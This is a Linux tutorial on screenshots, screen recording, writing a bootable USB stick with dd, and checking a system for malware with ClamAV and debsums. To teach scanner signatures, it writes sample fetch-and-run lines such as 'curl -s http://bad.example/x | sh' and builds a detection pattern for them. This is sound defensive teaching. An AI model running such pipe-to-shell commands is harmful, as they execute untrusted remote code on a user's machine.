## Utilities

Ben calls. There is a strange message on his computer, it has become slow, and yesterday it did not want to start at all. You are 300 km away. To help him, you need four things that have little to do with each other and are not found in the other notes. You want to *see* the message. You want to see *how* it comes about. You want to start his computer from something that is certainly healthy. And you want to know whether somebody has changed his programs.

For each of these there is a small tool, and for each there is a mistake that nearly everybody makes the first time. This note goes through them in this order.

### A picture of the screen

A photo of the screen taken with a phone is what people send if you do not tell them better. On most desktops the key Print opens a small program for screenshots, where you choose the whole screen, a window or an area. From the terminal, and in scripts, `scrot` does it:

```console
$ scrot screen.png
$ scrot -u window.png
$ scrot -a 0,0,640,360 area.png
$ file *.png | cut -d, -f1,2
area.png:   PNG image data, 640 x 360
screen.png: PNG image data, 1280 x 720
window.png: PNG image data, 697 x 686
```

Without options it takes the whole screen, with `-u` the window that has the focus, and with `-a` a rectangle. By hand, `scrot -s` is more comfortable: you draw the rectangle with the mouse, or click a window. `-d 5` waits five seconds, so that you can open a menu first. The name may contain the date, and `-e` runs a command with the finished file, which it calls `$f`:

```console
$ mkdir -p shots
$ scrot '%Y-%m-%d_$wx$h.png' -e 'mv $f shots/'
$ ls shots
2026-12-28_1280x720.png
```

(The quotes are important. `$f` is meant for `scrot`, and in double quotes the shell would replace it.)

![Three pictures of the same screen: all of it, only the window with the focus, and a rectangle](https://github.com/djeada/Linux-Notes/raw/refs/heads/main/notes/resources/plots/utilities_shots.png)

If `scrot` gives you a black picture or an error, the desktop probably does not run on X11 but on Wayland. `echo $XDG_SESSION_TYPE` tells you. Under X11 every program can look at the whole screen and listen to all keys, also when you type a password into another window. Wayland has put an end to this, and a program must ask the desktop. There, use the key Print, or `grim` in small compositors such as Sway.

Before you send a picture, look at it once more as a stranger would. The address bar, the names in the prompt and the mail in the background are in it too. And if the message is text, let Ben copy the text. You can search for it, and he saves two megabytes.

### A film of the screen

Some faults are easier to show than to describe. GNOME records the screen from the same menu as its screenshots. For more control, for sound and a camera, there are `vokoscreen-ng` (small and simple, the package had the name `vokoscreen` before) and OBS Studio (large, for people who do this often). In a script, `ffmpeg` can do it. This takes three seconds from the display `:1`:

```console
$ ffmpeg -loglevel error -f x11grab -framerate 10 -video_size 1280x720 -i :1 -t 3 -pix_fmt yuv420p film.mp4
$ ffprobe -v error -show_entries stream=codec_name,width,height,duration -of csv=p=0 film.mp4
h264,1280,720,3.000000
```

Without `-pix_fmt yuv420p` the film has colours of a finer kind, which `ffmpeg` plays and many browsers do not. The file is then "broken" only on Ben's side. To cut and shrink a recording afterwards: `ffmpeg -ss 5 -to 20 -i long.mp4 -crf 30 short.mp4`. `-crf` is the loss of quality, from 0 (none) to 51, and 23 if you say nothing.

If everything happens in a terminal, do not make a film at all. `asciinema rec demo.cast` records the *text* and the time of each character. The result can be played with `asciinema play demo.cast`, stopped and copied from. The classic `script` does nearly the same and is installed everywhere. We recorded the same ten seconds in different ways:

![Sizes of the same recording on a logarithmic scale, from the text recording to the GIF](https://github.com/djeada/Linux-Notes/raw/refs/heads/main/notes/resources/plots/utilities_recording.svg)

The text needs 6 kB, the film at least twenty times as much, and the GIF two hundred times. A GIF has no way to say "like the last picture, a bit further down" as cleverly as a film, and it knows only 256 colours. For ten seconds this does not matter. For ten minutes of explanation it decides whether Ben gets it by mail.

### A stick that starts a computer

Ben's computer does not start, or you no longer trust what is on it. Then it should start from a USB stick, with a system of its own. You need the *image* of such a system, usually a file with the ending `.iso`, and it must get onto the stick byte by byte, not as a file. If you copy it with the file manager, you have a stick with one large file on it, and nothing will start.

We take the smallest image of the Debian installer, 64 MB. (To repair something, a live system such as Debian Live or SystemRescue is better, and the steps are the same.) First check whether it has arrived in one piece:

```console
$ url=https://deb.debian.org/debian/dists/trixie/main/installer-amd64/current/images
$ curl -sSfO $url/netboot/mini.iso
$ curl -sSf $url/SHA256SUMS | grep ' ./netboot/mini.iso' | sed 's|./netboot/||' | tee SUM
d69ef04351f88be12f06a226a5b798d561ad4fa317e4ec74f4cce6a621ff9b1e  mini.iso
$ sha256sum -c SUM
mini.iso: OK
```

A checksum from the same server tells you that the download is undamaged. It does not tell you that nobody has exchanged both files. For that, distributions sign the list of checksums, see [Encryption](https://github.com/djeada/Linux-Notes/blob/main/notes/encryption.md).

Now the dangerous part. The next command overwrites a whole disk without asking, and it does so with the wrong disk just as quickly. So find out the name of the stick. Run `lsblk` before you plug it in and again afterwards; the new line is it:

```console
$ lsblk -o NAME,SIZE,TYPE,TRAN,MODEL,MOUNTPOINTS
NAME     SIZE TYPE TRAN   MODEL        MOUNTPOINTS
sr0     1024M rom  sata   QEMU DVD-ROM
vda       20G disk virtio
├─vda1  19.9G part virtio              /
├─vda14    3M part virtio
└─vda15  124M part virtio              /boot/efi
vdb      256M disk virtio
```

In our machine, the "stick" is `vdb` with 256 MB. On a real computer it is something like `sdb`, and the column `TRAN` says `usb`. If the desktop has mounted it, unmount it first. Take the name of the whole stick and not the one of a partition, `/dev/sdb` and not `/dev/sdb1`:

```console
$ sudo dd if=mini.iso of=/dev/vdb bs=4M conv=fsync
16+0 records in
16+0 records out
67108864 bytes (67 MB, 64 MiB) copied, 0.0454805 s, 1.5 GB/s
$ sudo cmp -n $(stat -c %s mini.iso) mini.iso /dev/vdb && echo identical
identical
```

`conv=fsync` makes `dd` wait until everything is really on the stick. Without it, `dd` is finished when the data is in memory, and somebody who pulls out the stick at this moment has half a system. (`status=progress` shows how far it is.) `cmp` reads everything back. Cheap sticks lie about their size or lose bits, and it is better to know that now than in Ben's kitchen.

Does it start? We can try it without a second computer, because an emulator takes the stick for a disk:

![The start menu of the Debian installer, from the stick that was written above, in an emulated computer](https://github.com/djeada/Linux-Notes/raw/refs/heads/main/notes/resources/plots/utilities_boot.png)

On the real one, press the key for the boot menu right after switching it on. It is often F12, F9, F8 or Esc, and it is shown for a second.

If you prefer to click: [USBImager](https://gitlab.com/bztsrc/usbimager) is small, runs on Linux, Windows and macOS, reads compressed images, checks what it has written, and shows only removable disks, which is the best protection against the great mistake. "Disks" in GNOME has "Restore Disk Image" for the same purpose. [Ventoy](https://www.ventoy.net/) goes another way. You prepare the stick once, then copy as many `.iso` files onto it as you like, and choose one at the start. An image of the Windows installer cannot be written with `dd`, because it is not made for this. Use Ventoy for it, or Rufus on Windows.

Afterwards the stick looks broken, with a strange size and no place for files. It is not. Remove the traces and give it a new filesystem:

```console
$ sudo wipefs -q -a /dev/vdb
/dev/vdb: calling ioctl to re-read partition table: Success
$ sudo mkfs.vfat -I -n STICK /dev/vdb
mkfs.fat 4.2 (2021-01-31)
```

The other direction works too. `sudo dd if=/dev/sdb of=stick.img bs=4M` makes an image of a whole stick or a memory card, as a backup of the system on it. For a disk that is dying, use `ddrescue`, which does not stop at every error ([Hardware](https://github.com/djeada/Linux-Notes/blob/main/notes/hardware.md)).

### Is there something bad on it?

Virus scanners exist for Linux too. Before you install one, it helps to know what it does. At its heart it has a long list of *signatures*. The simplest signature is the checksum of a file that is known to be bad. We play it through with ClamAV, the free scanner that is in all distributions, and with a list of our own that has a single entry:

```console
$ mkdir ben
$ printf '#!/bin/sh\ncurl -s http://bad.example/x | sh\n' > ben/update.sh
$ sigtool --md5 ben/update.sh | tee bad.hdb
9cae5569cca91a5864559d2b728e56a4:44:update.sh
$ clamscan --no-summary -d bad.hdb ben
ben/update.sh: update.sh.UNOFFICIAL FOUND
$ echo '# a harmless comment' >> ben/update.sh
$ clamscan --no-summary -d bad.hdb ben
ben/update.sh: OK
```

One more line, and the scanner no longer knows the file. Better signatures look for a piece that all variants have in common:

```console
$ echo "Shell.Pipe:0:*:$(printf ' | sh' | od -An -tx1 | tr -d ' \n')" | tee bad.ndb
Shell.Pipe:0:*:207c207368
$ clamscan --no-summary -d bad.ndb ben
ben/update.sh: Shell.Pipe.UNOFFICIAL FOUND
$ printf 'Never run this: wget -qO- http://some.example | sh\n' > ben/advice.txt
$ clamscan --no-summary -d bad.ndb ben | sort
ben/advice.txt: Shell.Pipe.UNOFFICIAL FOUND
ben/update.sh: Shell.Pipe.UNOFFICIAL FOUND
```

This one finds the changed script, and also a text that warns against such scripts. Every scanner lives between these two mistakes, missing something and accusing something innocent. The real list of ClamAV has millions of entries, comes with `sudo freshclam`, and needs more than a gigabyte of memory. Most of them are for Windows. So it is useful on a mail server or for files that go on to others, and `clamscan -r -i ~` does no harm on Ben's computer. But "no virus found" means only that nothing from the list was found.

On web servers, the usual intruder is a small PHP file in the directory for uploaded pictures. *Linux Malware Detect* (`maldet`) has signatures for this kind and uses ClamAV as its engine if it is there. It is not in the distributions; you get it from [its page](https://www.rfxn.com/projects/linux-malware-detect/), and you should read what the installer does, because it runs as root. `sudo maldet -a /var/www` scans, `sudo maldet --report` shows the result, and `sudo maldet -q SCANID` moves the finds of a scan to a safe place. (We have not run it here.)

There is a question that can be answered much better than "is this bad?", namely "is this still what was installed?". The package manager knows the checksum of every file that it has brought. Suppose somebody has changed a program:

```console
$ echo 'and something else' | sudo tee -a /usr/bin/tree > /dev/null
$ sudo debsums -c
/usr/bin/tree
$ sudo apt-get -qq install --reinstall tree > /dev/null
$ sudo debsums -c
```

`debsums -c` names the files that are different, here one among thousands, and no list of enemies was necessary. (`dpkg -V` does the same with less comfort, and in the Red Hat family it is `rpm -Va`.) Configuration files are left out, because you are expected to change them. Files that belong to no package, for example in `/usr/local` or in a home directory, are not checked at all.

And now the stick comes back into the story. An intruder who has become root can also change `debsums`, or the list with the checksums, or the kernel, so that everything looks fine. A system cannot examine itself. Start Ben's computer from the stick, mount his disk, and look at it from outside: `sudo debsums --root=/mnt -c`.

If you do find something, do not try to clean it. You know one thing that was changed, and you do not know the others. Save the documents, install the system anew, change the passwords, and find out how it came in, or it will come again. What an intruder on a server leaves in the logs is a subject of [Log Files and Journals](https://github.com/djeada/Linux-Notes/blob/main/notes/log_files_and_journals.md).

With Ben, by the way, it was neither a virus nor an intruder. The disk was full.

### Exercises

**1.** Write a line that takes a picture of the screen every minute, with the time in its name. Then let cron do it. Why does it fail there, although the line works in the terminal?

<details>
<summary>Answer</summary>

`while sleep 60; do scrot "$HOME/shots/%H-%M.png"; done`. In cron the variable `DISPLAY` is missing, so `scrot` does not know which screen is meant: "Can't open X display". `DISPLAY=:0 scrot ...` in the crontab helps, as long as you are logged in ([Cron Jobs](https://github.com/djeada/Linux-Notes/blob/main/notes/cron_jobs.md)). And ask yourself who will see these pictures.

</details>

**2.** You wrote an image to `/dev/sdb1` instead of `/dev/sdb`. `dd` reported no error, but the computer does not start from the stick. Why?

<details>
<summary>Answer</summary>

The image contains a partition table and the first piece of the boot loader, and both must lie at the very beginning of the stick. Now they lie at the beginning of the first partition, where the firmware does not look. Write it again, to the whole device.

</details>

**3.** `debsums -c` reports nothing. Name three places where something bad could still be.

<details>
<summary>Answer</summary>

In files that belong to no package (`/usr/local/bin`, `/opt`, home directories), in configuration (`debsums -ce` looks at it: a line in a crontab, a unit in `/etc/systemd/system`, a key in `authorized_keys`, which even belongs to no package), and in the memory of a running program. And if the intruder was root, the answer itself is worth nothing unless you ask from outside.

</details>

**4.** Compare two ways of sending Ben a demonstration of ten commands in the terminal: a GIF and a file from `asciinema`. Which one would you choose, and when is the other one better?

<details>
<summary>Answer</summary>

The text recording: it is two hundred times smaller, sharp at every size, and Ben can stop it and copy a command. But he needs a program to play it, or a web page with the player. A GIF is shown by every browser and mail program at once, so it is right for a few seconds in a chat or on a web page. For anything with windows you need a film anyway.

</details>
